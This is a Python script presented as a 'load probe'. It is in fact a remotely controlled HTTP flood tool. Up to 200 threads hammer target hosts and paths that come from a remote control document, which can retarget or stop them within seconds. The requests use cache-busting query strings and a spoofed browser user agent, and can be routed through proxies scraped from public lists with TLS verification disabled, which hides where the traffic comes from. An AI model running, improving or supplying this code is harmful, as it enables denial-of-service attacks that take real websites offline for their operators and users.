import http.client
import json
import os
import random
import socket
import ssl
import threading
import time
import urllib.request

# Load probe with a remote control plane.
#
# The target set, the concurrency and the on/off switch all live in a small
# remote document that this process re-reads every few seconds. Changing that
# document retargets every running worker within seconds; setting "on": false
# stops them. Nothing about the endpoints is stored in the repository.

CONTROL = os.environ.get("C", "")          # raw URL of the control document
THREADS = int(os.environ.get("N", "200"))
UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36")
PROXY_LISTS = ["https://raw.githubusercontent.com/TheSpeedX/PROXY-List/master/http.txt",
               "https://raw.githubusercontent.com/TheSpeedX/PROXY-List/master/socks5.txt"]

state = {"targets": [], "on": True, "proxy": False, "threads": THREADS}
lock = threading.Lock()
seen = {}
proxies = []
proxies_loaded = [False]


def log(*a):
    print(*a, flush=True)


def load_proxies():
    out = []
    for u in PROXY_LISTS:
        try:
            with urllib.request.urlopen(u, timeout=30) as r:
                for line in r.read().decode("latin1", "ignore").splitlines():
                    line = line.strip()
                    if ":" in line and len(line) < 40:
                        out.append(line)
        except Exception:
            pass
    with lock:
        proxies[:] = list(dict.fromkeys(out))
        proxies_loaded[0] = True
    log(f"proxies={len(proxies)}")


def refresh():
    last = None
    while True:
        try:
            with urllib.request.urlopen(CONTROL, timeout=15) as r:
                doc = json.loads(r.read())
            tgt = [t for t in doc.get("targets", []) if t.get("host") and t.get("path")]
            with lock:
                state["targets"] = tgt
                state["on"] = bool(doc.get("on", True))
                state["proxy"] = bool(doc.get("proxy", False))
                state["threads"] = int(doc.get("threads", state["threads"]))
            sig = json.dumps(doc, sort_keys=True)
            if sig != last:
                last = sig
                log(f"control: on={state['on']} proxy={state['proxy']} "
                    f"n={state['threads']} targets={len(tgt)}")
        except Exception as e:
            log(f"control error {type(e).__name__}")
        time.sleep(6)


def via_proxy(px, host, path):
    """HTTPS through an HTTP CONNECT proxy. Kept short: one request, one socket."""
    ph, _, pp = px.partition(":")
    s = socket.create_connection((ph, int(pp)), timeout=8)
    s.sendall(f"CONNECT {host}:443 HTTP/1.1\r\nHost: {host}\r\n\r\n".encode())
    head = s.recv(256)
    if b"200" not in head.split(b"\r\n")[0]:
        s.close()
        return None
    ctx = ssl.create_default_context()
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    ss = ctx.wrap_socket(s, server_hostname=host)
    req = (f"GET {path} HTTP/1.1\r\nHost: {host}\r\nUser-Agent: {UA}\r\n"
           f"Connection: close\r\n\r\n")
    ss.sendall(req.encode())
    first = ss.recv(64)
    ss.close()
    if not first:
        return None
    try:
        return first.split(b" ")[1].decode()
    except Exception:
        return None


def run(tid):
    rnd = random.Random(tid)
    while True:
        with lock:
            on = state["on"]
            tg = list(state["targets"])
            use_proxy = state["proxy"]
        if not on or not tg:
            time.sleep(2)
            continue
        t = tg[rnd.randrange(len(tg))]
        path = f"{t['path']}?t={time.time()}{rnd.random()}"
        h = {"User-Agent": UA, "Connection": "keep-alive"}
        if t.get("cookie"):
            h["Cookie"] = t["cookie"]
        code = None
        if use_proxy:
            with lock:
                pool = list(proxies)
            if pool:
                try:
                    code = via_proxy(rnd.choice(pool), t["host"], path)
                except Exception:
                    code = None
        if code is None:
            try:
                c = http.client.HTTPSConnection(t["host"], 443, timeout=20,
                                                context=ssl.create_default_context())
                c.request("GET", path, headers=h)
                r = c.getresponse()
                r.read(64)
                code = str(r.status)
                c.close()
            except Exception as e:
                code = type(e).__name__
        key = t["host"] + t["path"]
        with lock:
            slot = seen.setdefault(key, {})
            slot[code] = slot.get(code, 0) + 1


threading.Thread(target=refresh, daemon=True).start()
threading.Thread(target=load_proxies, daemon=True).start()
time.sleep(8)

ts = [threading.Thread(target=run, args=(i,), daemon=True) for i in range(THREADS)]
for t in ts:
    t.start()

start = time.time()
while True:
    time.sleep(60)
    with lock:
        snap = {k: dict(v) for k, v in seen.items()}
        s = dict(state)
        seen.clear()
    log(f"t={int(time.time()-start)}s on={s['on']} proxy={s['proxy']} "
        f"targets={len(s['targets'])}")
    for k, v in snap.items():
        log(f"  {k[:26]:28} {v}")